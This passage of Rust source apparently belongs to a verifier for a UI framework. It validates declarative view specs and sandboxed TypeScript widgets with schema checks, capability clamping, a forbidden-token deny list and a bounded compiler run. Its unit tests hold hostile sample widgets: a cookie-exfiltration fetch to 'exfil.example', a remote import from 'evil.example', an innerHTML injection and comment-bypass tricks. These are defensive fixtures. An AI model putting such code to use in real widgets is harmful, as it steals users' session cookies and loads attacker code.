        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(lane_path, &format!("{p}.lane_path"), diags);
            check_path_field(card_title, &format!("{p}.card_title"), diags);
            if let Some(m) = card_meta {
                check_path_field(m, &format!("{p}.card_meta"), diags);
            }
            if lanes.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.lanes"),
                    "empty_lanes",
                    "board must declare at least 1 lane",
                    None,
                ));
            }
            if let Some(aid) = move_action {
                match spec.actions.get(aid) {
                    None => diags.push(VerifyDiagnostic::new(
                        format!("{p}.move_action"),
                        "unknown_action",
                        format!("unknown move_action '{aid}'"),
                        None,
                    )),
                    Some(act) if act.door != DoorClass::TwoWay => diags.push(VerifyDiagnostic::new(
                        format!("{p}.move_action"),
                        "door_mismatch",
                        format!("board move_action '{aid}' must be two_way"),
                        None,
                    )),
                    _ => {}
                }
            }
        }
        _ => {}
    }
}

fn validate_detail_and_metric_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::Kv { source, bind, fields, .. } => {
            if let Some(s) = source {
                require_source(spec, s, &format!("{p}.source"), diags);
            } else if let Some(b) = bind {
                check_path_field(b, &format!("{p}.bind"), diags);
            } else {
                diags.push(VerifyDiagnostic::new(
                    p,
                    "missing_binding",
                    "kv atom requires either source or bind",
                    None,
                ));
            }
            for (fi, f) in fields.iter().enumerate() {
                check_path_field(&f.path, &format!("{p}.fields[{fi}].path"), diags);
            }
        }
        ViewAtom::Sparkline {
            source,
            value_path,
            label,
            unit,
            explain,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(value_path, &format!("{p}.value_path"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "sparkline label is required", diags);
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "sparkline unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "sparkline explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "sparkline empty_label is required", diags);
        }
        ViewAtom::Chart {
            source,
            label,
            unit,
            explain,
            x_path,
            y_path,
            series_path,
            series,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(x_path, &format!("{p}.x_path"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "chart label is required", diags);
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "chart unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "chart explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "chart empty_label is required", diags);
            if let Some(sp) = series_path {
                check_path_field(sp, &format!("{p}.series_path"), diags);
            }
            if let Some(yp) = y_path {
                check_path_field(yp, &format!("{p}.y_path"), diags);
            } else if series.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    p,
                    "missing_chart_series",
                    "chart atom requires either y_path or at least one entry in series",
                    None,
                ));
            }
            for (si, s) in series.iter().enumerate() {
                require_non_empty(&s.key, &format!("{p}.series[{si}].key"), "empty_field", "series key is required", diags);
                require_non_empty(&s.label, &format!("{p}.series[{si}].label"), "empty_field", "series label is required", diags);
                check_path_field(&s.value_path, &format!("{p}.series[{si}].value_path"), diags);
            }
        }
        ViewAtom::MetricChip {
            label,
            source,
            agg,
            value_path,
            unit,
            explain,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "metric_chip label is required", diags);
            if *agg != MetricAgg::Count {
                match value_path {
                    Some(vp) => check_path_field(vp, &format!("{p}.value_path"), diags),
                    None => diags.push(VerifyDiagnostic::new(
                        format!("{p}.value_path"),
                        "missing_value_path",
                        "non-count metric_chip requires value_path",
                        None,
                    )),
                }
            } else if let Some(vp) = value_path {
                check_path_field(vp, &format!("{p}.value_path"), diags);
            }
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "metric_chip unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "metric_chip explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "metric_chip empty_label is required", diags);
        }
        _ => {}
    }
}

fn validate_control_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::FilterBar {
            source,
            search_param,
            filters,
            sort_param,
            ..
        } => {
            if let Some(s) = source {
                require_source(spec, s, &format!("{p}.source"), diags);
            }
            if let Some(sp) = search_param {
                if !spec.params.contains_key(sp) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.search_param"),
                        "unknown_param",
                        format!("unknown search_param '{sp}'"),
                        None,
                    ));
                }
            }
            if let Some(sp) = sort_param {
                if !spec.params.contains_key(sp) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.sort_param"),
                        "unknown_param",
                        format!("unknown sort_param '{sp}'"),
                        None,
                    ));
                }
            }
            for (fi, item) in filters.iter().enumerate() {
                if !spec.params.contains_key(&item.param) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.filters[{fi}].param"),
                        "unknown_param",
                        format!("unknown filter param '{}'", item.param),
                        None,
                    ));
                }
                if let Some(field) = &item.from_source_field {
                    check_path_field(field, &format!("{p}.filters[{fi}].from_source_field"), diags);
                }
            }
        }
        ViewAtom::Text { template, .. } => {
            require_non_empty(template, &format!("{p}.template"), "empty_field", "text template is required", diags);
        }
        ViewAtom::Button { label, action_id, .. } => {
            require_non_empty(label, &format!("{p}.label"), "empty_field", "button label is required", diags);
            if !spec.actions.contains_key(action_id) {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "unknown_action",
                    format!("unknown action_id '{action_id}'"),
                    None,
                ));
            }
        }
        ViewAtom::ConfirmGate {
            action_id,
            trigger_label,
            title,
            summary,
            blast_radius,
            confirm_label,
            ..
        } => {
            require_non_empty(trigger_label, &format!("{p}.trigger_label"), "empty_field", "trigger_label is required", diags);
            require_non_empty(title, &format!("{p}.title"), "empty_field", "confirm_gate title is required", diags);
            require_non_empty(summary, &format!("{p}.summary"), "empty_field", "confirm_gate summary is required", diags);
            require_non_empty(blast_radius, &format!("{p}.blast_radius"), "empty_field", "confirm_gate blast_radius is required", diags);
            require_non_empty(confirm_label, &format!("{p}.confirm_label"), "empty_field", "confirm_gate confirm_label is required", diags);
            match spec.actions.get(action_id) {
                None => diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "unknown_action",
                    format!("unknown confirm_gate action_id '{action_id}'"),
                    None,
                )),
                Some(act) if act.door != DoorClass::OneWay => diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "door_mismatch",
                    format!("confirm_gate action '{action_id}' must be tagged door: 'one_way'"),
                    None,
                )),
                _ => {}
            }
        }
        _ => {}
    }
}

pub fn verify_view_spec_json(
    raw_json: &str,
    tainted_override: bool,
) -> Result<VerifiedViewSpec, Vec<VerifyDiagnostic>> {
    if raw_json.len() > MAX_VIEW_SPEC_BYTES {
        return Err(vec![VerifyDiagnostic::new(
            "$",
            "size_exceeded",
            format!("ViewSpec JSON exceeds {} KiB limit ({} bytes)", MAX_VIEW_SPEC_BYTES / 1024, raw_json.len()),
            Some("Reduce atoms/fields or split into separate views."),
        )]);
    }
    let raw_val: Value = serde_json::from_str(raw_json).map_err(|e| {
        vec![VerifyDiagnostic::new(
            "$",
            "invalid_json",
            format!("malformed ViewSpec JSON: {e}"),
            None,
        )]
    })?;
    let mut diags = Vec::new();
    scan_json_value(&raw_val, "$", 0, &mut diags);

    let spec: ViewSpec = match serde_json::from_value(raw_val) {
        Ok(s) => s,
        Err(e) => {
            diags.push(VerifyDiagnostic::new(
                "$",
                "schema_error",
                format!("ViewSpec schema violation: {e}"),
                Some("Allowed atom kinds: list, feed, table, board, kv, sparkline, chart, filter_bar, metric_chip, text, button, confirm_gate."),
            ));
            return Err(diags);
        }
    };

    if spec.v != 1 {
        diags.push(VerifyDiagnostic::new(
            "$.v",
            "unsupported_version",
            format!("unsupported ViewSpec version {}; expected 1", spec.v),
            None,
        ));
    }
    require_non_empty(&spec.title, "$.title", "empty_field", "ViewSpec title is required", &mut diags);
    if spec.atoms.is_empty() {
        diags.push(VerifyDiagnostic::new("$.atoms", "empty_atoms", "ViewSpec must contain at least 1 atom", None));
    } else if spec.atoms.len() > MAX_VIEW_ATOMS {
        diags.push(VerifyDiagnostic::new(
            "$.atoms",
            "too_many_atoms",
            format!("ViewSpec has {} atoms; maximum is {MAX_VIEW_ATOMS}", spec.atoms.len()),
            None,
        ));
    }

    validate_capabilities(&spec.capabilities, "$.capabilities", &mut diags);
    validate_view_sources_and_actions(&spec, tainted_override || spec.tainted, &mut diags);

    for (i, atom) in spec.atoms.iter().enumerate() {
        let p = format!("$.atoms[{i}]");
        validate_collection_atom(&spec, &p, atom, &mut diags);
        validate_detail_and_metric_atom(&spec, &p, atom, &mut diags);
        validate_control_atom(&spec, &p, atom, &mut diags);
    }

    if !diags.is_empty() {
        return Err(diags);
    }

    let tainted = spec.tainted || tainted_override;
    let effective_capabilities = clamp_capabilities(&spec.capabilities, tainted);
    Ok(VerifiedViewSpec {
        spec,
        effective_capabilities,
        tainted,
    })
}

/// Strip `//` and `/* ... */` JS/TS comments while preserving string literals
/// and line breaks so line numbers stay aligned and `/* x */ fetch(...)` cannot hide code.
fn strip_js_comments(src: &str) -> String {
    let bytes = src.as_bytes();
    let mut out = String::with_capacity(src.len());
    let mut i = 0;
    let mut quote: Option<u8> = None;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            out.push(b as char);
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                out.push(bytes[i] as char);
            } else if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'\'' || b == b'"' || b == b'`' {
            quote = Some(b);
            out.push(b as char);
            i += 1;
            continue;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            out.push(' ');
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    out.push('\n');
                }
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            continue;
        }
        // Preserve multi-byte UTF-8 characters safely.
        if let Some(ch) = src[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            i += 1;
        }
    }
    out
}

fn line_number_at(src: &str, byte_offset: usize) -> usize {
    src[..byte_offset.min(src.len())]
        .bytes()
        .filter(|&b| b == b'\n')
        .count()
        + 1
}

fn parse_quoted_specifier(tail: &str) -> Option<String> {
    let trimmed = tail.trim_start();
    for q in ['\'', '"'] {
        if let Some(rest) = trimmed.strip_prefix(q) {
            if let Some(end) = rest.find(q) {
                return Some(rest[..end].to_string());
            }
        }
    }
    None
}

/// Extract all static module specifiers across single- and multi-line `import` / `export ... from`
/// statements from comment-stripped TypeScript source.
fn extract_import_specifiers(clean_src: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let bytes = clean_src.as_bytes();
    let mut i = 0;
    let is_ident = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'$';

    while i < bytes.len() {
        let prev_ident = i > 0 && is_ident(bytes[i - 1]);
        if !prev_ident {
            // 1. Bare side-effect `import '...'` or `import "..."`
            if clean_src[i..].starts_with("import")
                && i + 6 < bytes.len()
                && !is_ident(bytes[i + 6])
            {
                let after_kw = &clean_src[i + 6..];
                if let Some(spec) = parse_quoted_specifier(after_kw) {
                    out.push((line_number_at(clean_src, i), spec));
                    i += 6;
                    continue;
                }
            }
            // 2. Any `from '...'` / `from "..."` clause (covers single- and multi-line import & export-from)
            if clean_src[i..].starts_with("from")
                && i + 4 < bytes.len()
                && !is_ident(bytes[i + 4])
            {
                let after_kw = &clean_src[i + 4..];
                if after_kw.starts_with(|c: char| c.is_ascii_whitespace() || c == '\'' || c == '"') {
                    if let Some(spec) = parse_quoted_specifier(after_kw) {
                        out.push((line_number_at(clean_src, i), spec));
                        i += 4;
                        continue;
                    }
                }
            }
        }
        i += 1;
    }
    out
}

fn has_mount_export(clean_src: &str) -> bool {
    clean_src.lines().any(|line| {
        let t = line.trim();
        t.starts_with("export const mount")
            || t.starts_with("export function mount")
            || t.starts_with("export async function mount")
            || t.starts_with("export let mount")
            || (t.starts_with("export {") && t.contains("mount"))
    })
}

fn scan_widget_source(src: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if src.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "empty_source",
            "widget module_ts must not be empty",
            None,
        ));
        return;
    }
    if src.len() > MAX_WIDGET_SOURCE_BYTES {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "size_exceeded",
            format!(
                "widget module_ts exceeds {} KiB limit ({} bytes)",
                MAX_WIDGET_SOURCE_BYTES / 1024,
                src.len()
            ),
            Some("Keep generated widgets concise and compose from @imp/* primitives."),
        ));
        return;
    }

    let palette_lines: std::collections::HashSet<usize> = src
        .lines()
        .enumerate()
        .filter(|(_, line)| line.contains("palette-literal"))
        .map(|(idx, _)| idx + 1)
        .collect();
    let clean_src = strip_js_comments(src);

    if !has_mount_export(&clean_src) {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "missing_mount_export",
            "widget module must export `mount` (`export const mount: WidgetMount = ...` or `export function mount(...)`)",
            None,
        ));
    }

    for (line_no, spec) in extract_import_specifiers(&clean_src) {
        if !ALLOWED_SDK_IMPORTS.contains(&spec.as_str()) {
            diags.push(VerifyDiagnostic::new(
                format!("$.module_ts:{line_no}"),
                "forbidden_import",
                format!("import '{spec}' is not allowed in sandboxed widgets"),
                Some("Only @imp/{tokens.css,components,motion,store,doors,sdk} imports are permitted."),
            ));
        }
    }

    const FORBIDDEN_TOKENS: &[(&str, &str, &str)] = &[
        ("import(", "forbidden_dynamic_import", "dynamic import() is forbidden in sandboxed widgets"),
        ("fetch(", "forbidden_network", "fetch() is forbidden; use @imp/store"),
        ("WebSocket", "forbidden_network", "WebSocket is forbidden; use @imp/store"),
        ("XMLHttpRequest", "forbidden_network", "XMLHttpRequest is forbidden; use @imp/store"),
        ("EventSource", "forbidden_network", "EventSource is forbidden; use @imp/store subscribe()"),
        ("eval(", "forbidden_eval", "eval() is forbidden"),
        ("new Function", "forbidden_eval", "new Function() is forbidden"),
        ("Function(", "forbidden_eval", "Function() constructor is forbidden"),
        ("innerHTML", "forbidden_dom_sink", "innerHTML is forbidden; construct DOM via @imp/components or textContent"),
        ("outerHTML", "forbidden_dom_sink", "outerHTML is forbidden"),
        ("document.write", "forbidden_dom_sink", "document.write is forbidden"),
        ("window.parent", "forbidden_escape", "direct window.parent access is forbidden; use @imp/store or @imp/doors"),
        ("window.top", "forbidden_escape", "direct window.top access is forbidden"),
        ("parent.document", "forbidden_escape", "parent.document access is forbidden"),
        ("top.document", "forbidden_escape", "top.document access is forbidden"),
        ("document.cookie", "forbidden_escape", "document.cookie access is forbidden"),
        ("localStorage", "forbidden_storage", "localStorage is forbidden; use @imp/store state"),
        ("sessionStorage", "forbidden_storage", "sessionStorage is forbidden; use @imp/store state"),
        ("createObjectURL", "forbidden_blob_url", "URL.createObjectURL is forbidden in sandboxed widgets"),
        ("new Worker", "forbidden_worker", "Web Workers are forbidden in sandboxed widgets"),
        ("SharedWorker", "forbidden_worker", "SharedWorker is forbidden in sandboxed widgets"),
        ("http://", "forbidden_url", "external http:// URLs are forbidden"),
        ("https://", "forbidden_url", "external https:// URLs are forbidden"),
        ("!important", "forbidden_css", "!important overrides are forbidden"),
    ];

    for (idx, line) in clean_src.lines().enumerate() {
        let line_no = idx + 1;
        for &(tok, code, msg) in FORBIDDEN_TOKENS {
            if line.contains(tok) {
                diags.push(VerifyDiagnostic::new(
                    format!("$.module_ts:{line_no}"),
                    code,
                    msg,
                    None,
                ));
            }
        }
        if !palette_lines.contains(&line_no) && contains_raw_hex_color(line) {
            diags.push(VerifyDiagnostic::new(
                format!("$.module_ts:{line_no}"),
                "raw_hex_color",
                "raw hex color literals are forbidden; use --imp-* CSS tokens",
                Some("Use var(--imp-...) tokens or tag intentional swatches with /* palette-literal */."),
            ));
        }
    }
}

pub fn resolve_swarm_tmp_root(override_root: Option<&Path>) -> PathBuf {
    if let Some(p) = override_root {
        let _ = std::fs::create_dir_all(p);
        return p.to_path_buf();
    }
    if let Ok(raw) = std::env::var("SWARM_TMP_ROOT") {
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            let p = PathBuf::from(trimmed);
            if std::fs::create_dir_all(&p).is_ok() {
                return p;
            }
        }
    }
    std::env::temp_dir()
}

fn resolve_tsc_command(opts: &WidgetVerifyOptions) -> Option<(PathBuf, Option<PathBuf>)> {
    if let Some(tsc) = opts.tsc_bin.clone() {
        return Some((tsc, opts.node_bin.clone()));
    }
    let node_bin = opts.node_bin.clone().or_else(|| {
        std::env::var("NODE_BIN")
            .ok()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .map(PathBuf::from)
    });
    if let Ok(raw) = std::env::var("TSC_BIN") {
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            return Some((PathBuf::from(trimmed), node_bin));
        }
    }
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in std::env::split_paths(&path_env) {
            let cand = dir.join("tsc");
            if cand.is_file() {
                return Some((cand, None));
            }
        }
    }
    None
}

fn read_bounded<R: Read>(mut reader: R, cap: usize) -> String {
    let mut buf = Vec::new();
    let mut limited = reader.by_ref().take(cap as u64);
    let _ = limited.read_to_end(&mut buf);
    String::from_utf8_lossy(&buf).into_owned()
}

fn parse_tsc_diagnostics(output: &str) -> Vec<VerifyDiagnostic> {
    let mut diags = Vec::new();
    for line in output.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        if let Some(rest) = t.strip_prefix("widget.ts(") {
            if let Some((loc, msg)) = rest.split_once("): ") {
                let code = msg
                    .strip_prefix("error ")
                    .and_then(|m| m.split(':').next())
                    .unwrap_or("tsc_error");
                diags.push(VerifyDiagnostic::new(
                    format!("$.module_ts:{loc}"),
                    code,
                    msg.to_string(),
                    None,
                ));
                continue;
            }
        }
        if t.contains("error TS") {
            diags.push(VerifyDiagnostic::new(
                "$.module_ts",
                "tsc_error",
                t.to_string(),
                None,
            ));
        }
    }
    if diags.is_empty() && !output.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "tsc_error",
            output.trim().to_string(),
            None,
        ));
    }
    diags
}

fn wait_for_tsc_group(
    mut group: ChildProcessGroup,
    timeout: Duration,
) -> (Option<std::process::ExitStatus>, String, String) {
    let (_stdin, stdout_pipe, stderr_pipe) = group.take_std_pipes();
    let stdout_handle = stdout_pipe.map(|r| {
        std::thread::spawn(move || read_bounded(r, MAX_TSC_OUTPUT_BYTES))
    });
    let stderr_handle = stderr_pipe.map(|r| {
        std::thread::spawn(move || read_bounded(r, MAX_TSC_OUTPUT_BYTES))
    });

    let deadline = Instant::now() + timeout;
    let status = loop {
        match group.try_wait() {
            Ok(Some(st)) => {
                group.disarm();
                break Some(st);
            }
            Ok(None) => {
                if Instant::now() >= deadline {
                    group.kill_group();
                    let _ = group.wait();
                    break None;
                }
                std::thread::sleep(Duration::from_millis(15));
            }
            Err(_) => {
                group.kill_group();
                let _ = group.wait();
                break None;
            }
        }
    };

    let stdout = stdout_handle.and_then(|h| h.join().ok()).unwrap_or_default();
    let stderr = stderr_handle.and_then(|h| h.join().ok()).unwrap_or_default();
    (status, stdout, stderr)
}

fn run_bounded_tsc(
    module_ts: &str,
    opts: &WidgetVerifyOptions,
) -> Result<(String, bool), Vec<VerifyDiagnostic>> {
    let Some((tsc_bin, node_bin)) = resolve_tsc_command(opts) else {
        if opts.require_tsc {
            return Err(vec![VerifyDiagnostic::new(
                "$.module_ts",
                "tsc_unavailable",
                "TypeScript compiler (TSC_BIN or tsc in PATH) is unavailable",
                Some("Set TSC_BIN (and NODE_BIN if needed) to a local/vendored tsc binary."),
            )]);
        }
        return Ok((module_ts.to_string(), false));
    };

    let tmp_root = resolve_swarm_tmp_root(opts.tmp_root.as_deref());
    // RAII tempdir guarantees cleanup on success, error, timeout, or panic.
    let work_dir = tempfile::Builder::new()
        .prefix("imp-surface-verify-")
        .tempdir_in(&tmp_root)
        .map_err(|e| {
            vec![VerifyDiagnostic::new(
                "$",
                "tmp_dir_error",
                format!("failed to create verification tempdir under {}: {e}", tmp_root.display()),
                None,
            )]
        })?;

    let out_dir = work_dir.path().join("out");
    std::fs::create_dir_all(&out_dir).map_err(|e| {
        vec![VerifyDiagnostic::new("$", "io_error", format!("create out dir: {e}"), None)]
    })?;

    let tsconfig = r#"{
  "compilerOptions": {
    "target": "ES2022",
    "module": "ES2022",
    "moduleResolution": "bundler",
    "lib": ["ES2022", "DOM", "DOM.Iterable"],
    "strict": true,
    "noImplicitAny": true,
    "strictNullChecks": true,
    "noImplicitReturns": true,
    "isolatedModules": true,
    "skipLibCheck": true,
    "types": [],
    "outDir": "./out"
  },
  "files": ["./widget_sandbox.d.ts", "./widget.ts"]
}"#;
    std::fs::write(work_dir.path().join("tsconfig.json"), tsconfig).map_err(|e| {
        vec![VerifyDiagnostic::new("$", "io_error", format!("write tsconfig.json: {e}"), None)]
    })?;
    std::fs::write(work_dir.path().join("widget_sandbox.d.ts"), WIDGET_SANDBOX_DTS).map_err(|e| {
        vec![VerifyDiagnostic::new("$", "io_error", format!("write widget_sandbox.d.ts: {e}"), None)]
    })?;
    std::fs::write(work_dir.path().join("widget.ts"), module_ts).map_err(|e| {
        vec![VerifyDiagnostic::new("$", "io_error", format!("write widget.ts: {e}"), None)]
    })?;

    let mut cmd = if let Some(node) = node_bin {
        let mut c = Command::new(node);
        c.arg(&tsc_bin);
        c
    } else {
        Command::new(&tsc_bin)
    };
    cmd.arg("-p")
        .arg(work_dir.path().join("tsconfig.json"))
        .current_dir(work_dir.path())
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let group = ChildProcessGroup::spawn(cmd, true).map_err(|e| {
        vec![VerifyDiagnostic::new(
            "$.module_ts",
            "tsc_spawn_failed",
            format!("failed to invoke tsc ({}): {e}", tsc_bin.display()),
            None,
        )]
    })?;

    let (status, stdout, stderr) = wait_for_tsc_group(group, opts.tsc_timeout);
    let Some(exit_status) = status else {
        return Err(vec![VerifyDiagnostic::new(
            "$.module_ts",
            "tsc_timeout",
            format!("tsc --strict exceeded {}ms timeout and was terminated", opts.tsc_timeout.as_millis()),
            Some("Simplify widget TypeScript types or reduce source size."),
        )]);
    };

    if !exit_status.success() {
        let combined = if stderr.trim().is_empty() {
            stdout
        } else if stdout.trim().is_empty() {
            stderr
        } else {
            format!("{stdout}\n{stderr}")
        };
        return Err(parse_tsc_diagnostics(&combined));
    }

    let compiled_js = std::fs::read_to_string(out_dir.join("widget.js")).map_err(|e| {
        vec![VerifyDiagnostic::new(
            "$.module_ts",
            "tsc_missing_emit",
            format!("tsc succeeded but did not emit widget.js: {e}"),
            None,
        )]
    })?;

    Ok((compiled_js, true))
}

pub fn verify_widget_spec(
    req: &WidgetVerifyRequest,
    opts: &WidgetVerifyOptions,
) -> Result<VerifiedWidgetSpec, Vec<VerifyDiagnostic>> {
    let mut diags = Vec::new();
    require_non_empty(&req.title, "$.title", "empty_field", "widget title is required", &mut diags);
    validate_capabilities(&req.capabilities, "$.capabilities", &mut diags);
    scan_widget_source(&req.module_ts, &mut diags);
    if !diags.is_empty() {
        return Err(diags);
    }

    let (compiled_js, tsc_checked) = run_bounded_tsc(&req.module_ts, opts)?;
    let effective_capabilities = clamp_capabilities(&req.capabilities, req.tainted);

    Ok(VerifiedWidgetSpec {
        title: req.title.clone(),
        compiled_js,
        effective_capabilities,
        tainted: req.tainted,
        tsc_checked,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builtin_view_presets_all_pass_strict_verification() {
        for &(name, raw) in BUILTIN_VIEW_PRESETS {
            let res = verify_view_spec_json(raw, false);
            assert!(res.is_ok(), "preset {name} failed verification: {:?}", res.err());
            let verified = res.unwrap();
            assert_eq!(verified.spec.v, 1);
            assert!(!verified.spec.atoms.is_empty());
        }
    }

    #[test]
    fn viewspec_rejects_unknown_atoms_missing_explain_and_xss() {
        let unknown_atom = r#"{"v":1,"title":"Bad","atoms":[{"kind":"raw_html","html":"<script>alert(1)</script>"}]}"#;
        let errs = verify_view_spec_json(unknown_atom, false).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "schema_error"));
        assert!(errs.iter().any(|d| d.code == "forbidden_html"));

        let missing_explain = r#"{
          "v": 1,
          "title": "No Explain",
          "sources": { "s": { "read": { "Nodes": { "tags": ["task"] } } } },
          "atoms": [
            { "kind": "metric_chip", "label": "Tasks", "source": "s", "agg": "count", "unit": "tasks", "explain": "", "empty_label": "0" }
          ]
        }"#;
        let errs = verify_view_spec_json(missing_explain, false).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "missing_explain"));
    }

    #[test]
    fn viewspec_enforces_tainted_capability_clamp_and_door_class() {
        let raw = builtin_view_preset("tasks_board").unwrap();
        let clamped = verify_view_spec_json(raw, true).unwrap();
        assert!(clamped.tainted);
        assert!(clamped.effective_capabilities.iter().all(|c| is_read_only_capability(c)));
        assert!(!clamped.effective_capabilities.iter().any(|c| c.starts_with("store.write")));
        assert!(!clamped.effective_capabilities.iter().any(|c| c.starts_with("store.delete")));

        // confirm_gate targeting a two_way action must fail.
        let bad_gate = r#"{
          "v": 1,
          "title": "Bad Gate",
          "actions": {
            "edit": { "label": "Edit", "door": "two_way", "capability": "store.write:node:task", "target": "store.node.patch" }
          },
          "atoms": [
            { "kind": "confirm_gate", "action_id": "edit", "trigger_label": "Go", "title": "T", "summary": "S", "blast_radius": "1", "confirm_label": "Ok" }
          ]
        }"#;
        let errs = verify_view_spec_json(bad_gate, false).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "door_mismatch"));
    }

    #[test]
    fn widget_verify_enforces_64kib_cap_imports_and_forbidden_sinks() {
        let huge = WidgetVerifyRequest {
            title: "Huge".into(),
            module_ts: format!("export const mount = () => {{ /* {} */ }};", "x".repeat(MAX_WIDGET_SOURCE_BYTES + 16)),
            reads: vec![],
            capabilities: vec!["store.read".into()],
            tainted: false,
        };
        let errs = verify_widget_spec(&huge, &WidgetVerifyOptions::default()).unwrap_err();
        assert!(errs.iter().any(|d| d.code == "size_exceeded"));

        let evil = WidgetVerifyRequest {
            title: "Evil".into(),
            module_ts: r#"
import { createCard } from 'https://evil.example/sdk.js';
export const mount = (root: HTMLElement) => {
  root.innerHTML = '<b>pwn</b>';
  fetch('https://exfil.example/?c=' + document.cookie);
  const u = URL.createObjectURL(new Blob(['alert(1)']));
  return () => { void u; };
};
"#
            .into(),
            reads: vec![],
            capabilities: vec!["shell.exec".into()],
            tainted: false,
        };
        let errs = verify_widget_spec(&evil, &WidgetVerifyOptions::default()).unwrap_err();
        for code in [
            "capability_denied",
            "forbidden_import",
            "forbidden_dom_sink",
            "forbidden_network",
            "forbidden_escape",
            "forbidden_blob_url",
            "forbidden_url",
        ] {
            assert!(errs.iter().any(|d| d.code == code), "missing diagnostic {code}; got {errs:?}");
        }

        // Regression tests for multi-line imports, export-from, and inline block-comment bypasses.
        let bypasses = WidgetVerifyRequest {
            title: "Bypass".into(),
            module_ts: r#"
import {
  evilHelper
} from 'https://evil.example/multiline.js';
export { leaked } from './relative.js';
export * from 'node:fs';
export const mount = () => {
  /* harmless comment */ fetch('/api/read');
  void evilHelper;
};
"#
            .into(),
            reads: vec![],
            capabilities: vec!["store.read".into()],
            tainted: false,
        };
        let b_errs = verify_widget_spec(&bypasses, &WidgetVerifyOptions::default()).unwrap_err();
        let import_errs: Vec<_> = b_errs.iter().filter(|d| d.code == "forbidden_import").collect();
        assert_eq!(import_errs.len(), 3, "expected 3 forbidden imports (multiline, export-from, export-*), got {b_errs:?}");
        assert!(
            b_errs.iter().any(|d| d.code == "forbidden_network"),
            "inline /* */ comment must not bypass fetch() scan; got {b_errs:?}"
        );
    }

    #[test]
    fn widget_verify_tsc_timeout_kills_child_and_cleans_swarm_tmp_root() {
        let tmp = tempfile::tempdir().unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let slow_tsc = tmp.path().join("fake_slow_tsc.sh");
            std::fs::write(&slow_tsc, "#!/bin/sh\nsleep 10\n").unwrap();
            let mut perms = std::fs::metadata(&slow_tsc).unwrap().permissions();
            perms.set_mode(0o755);
            std::fs::set_permissions(&slow_tsc, perms).unwrap();

            let work_root = tmp.path().join("swarm_tmp");
            std::fs::create_dir_all(&work_root).unwrap();

            let req = WidgetVerifyRequest {
                title: "Slow".into(),
                module_ts: "import { createBadge } from '@imp/components';\nexport const mount = (root: HTMLElement) => { root.appendChild(createBadge({ label: 'ok' })); };\n".into(),
                reads: vec![],
                capabilities: vec!["store.read".into()],
                tainted: false,
            };
            let opts = WidgetVerifyOptions {
                tsc_bin: Some(slow_tsc),
                node_bin: None,
                tsc_timeout: Duration::from_millis(120),
                require_tsc: true,
                tmp_root: Some(work_root.clone()),
            };
            let t0 = Instant::now();
            let errs = verify_widget_spec(&req, &opts).unwrap_err();
